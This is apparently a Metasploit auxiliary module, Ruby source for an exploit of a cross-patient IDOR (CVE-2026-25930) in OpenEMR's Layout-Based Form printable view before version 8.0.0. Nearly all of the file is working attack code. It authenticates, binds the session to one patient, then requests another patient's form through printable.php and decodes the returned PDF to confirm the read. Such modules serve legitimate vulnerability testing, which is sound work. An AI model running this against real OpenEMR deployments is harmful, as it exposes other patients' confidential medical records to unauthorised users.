##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'zlib'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 LBF Printable Cross-Patient IDOR',
        'Description' => %q{
          Insecure Direct Object Reference (CWE-639) in the OpenEMR Layout-Based Form (LBF)
          printable view prior to 8.0.0. interface/forms/LBF/printable.php reads patientid,
          formid and visitid directly from the request and renders the form to PDF without
          verifying the form belongs to the session's active patient/encounter. The field
          values are fetched by lbf_current_value(), whose normal-field branch runs
          "SELECT field_value FROM lbf_data WHERE form_id = ?" keyed ONLY by the request formid
          (no pid binding). Any authenticated user with LBF access can therefore print any
          patient's encounter forms by enumerating form IDs. The 8.0.0 fix (commit 8c76acd)
          forces $patientid to the session pid and verifies forms.pid of the requested formid
          equals the session pid (else HTTP 404). This module binds the session to patient A
          (PID_A) via set_pid, then prints patient B's LBF form (FORMID) and confirms B's seeded
          marker field value appears in the returned PDF - a cross-patient read the fixed build
          blocks. Read-only: it reads an operator-seeded throwaway LBF form; nothing is written.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25930'], ['URL', 'https://github.com/openemr/openemr/commit/8c76acdd226007cc4ff3eccd3ca6193e0be6e699']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username (any user with LBF access)', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID_A', [true, 'Session-bound patient (attacker is on this patient)', 1001]),
        OptInt.new('PID_B', [true, 'Victim patient whose LBF form is read cross-patient', 1002]),
        OptString.new('FORMNAME', [true, 'LBF layout id (formname) of the seeded form', 'LBFamndr']),
        OptInt.new('FORMID', [true, 'form_id of the victim LBF form instance', 778001]),
        OptInt.new('VISITID', [true, 'encounter id of the victim LBF form', 778001]),
        OptString.new('MARKER', [true, 'Distinctive marker stored in the victim LBF field', 'AMNDRLBFB-x7-crosspatient'])
      ]
    )
  end

  # Inflate every FlateDecode stream in the PDF, strip UTF-16BE null bytes, concat.
  def pdf_text(body)
    out = +''
    body.scan(/stream\r?\n(.*?)\r?\nendstream/m) do |m|
      begin
        out << Zlib::Inflate.inflate(m[0])
      rescue StandardError
        next
      end
    end
    out.delete("\x00")
  end

  def run
    cookie = do_login
    return if cookie.nil?

    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
      'cookie' => cookie,
      'vars_get' => { 'set_pid' => datastore['PID_A'].to_s, 'site' => datastore['SITE'] }
    )

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'forms', 'LBF', 'printable.php'),
      'cookie' => cookie,
      'vars_get' => {
        'formname' => datastore['FORMNAME'], 'patientid' => datastore['PID_B'].to_s,
        'formid' => datastore['FORMID'].to_s, 'visitid' => datastore['VISITID'].to_s,
        'isform' => '0', 'site' => datastore['SITE']
      }
    )
    unless res
      print_error('No response from printable.php')
      return
    end

    body = res.body.to_s
    ctype = res.headers['Content-Type'].to_s
    marker = datastore['MARKER']
    text = pdf_text(body)
    cross = text.include?(marker) || body.include?(marker)

    print_status("session bound to PID_A=#{datastore['PID_A']}")
    print_status("GET printable.php patientid=#{datastore['PID_B']} formid=#{datastore['FORMID']} -> HTTP #{res.code}, ctype=#{ctype.inspect}, bytes=#{body.length}, decoded=#{text.length}")
    print_status("victim marker in rendered form=#{cross}")

    if cross
      print_good("CVE-2026-25930 confirmed - while bound to patient #{datastore['PID_A']}, printable.php " \
                 "rendered patient #{datastore['PID_B']}'s LBF form content (marker present). The 8.0.0 fix " \
                 "(8c76acd) binds patientid to the session pid and 404s a formid owned by another patient. " \
                 "Cross-patient IDOR.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: "LBF printable cross-patient read (PID_A=#{datastore['PID_A']} read PID_B=#{datastore['PID_B']} form #{datastore['FORMID']})")
    else
      print_error('Not confirmed (victim marker absent - form not seeded, or build patched to bind session pid)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
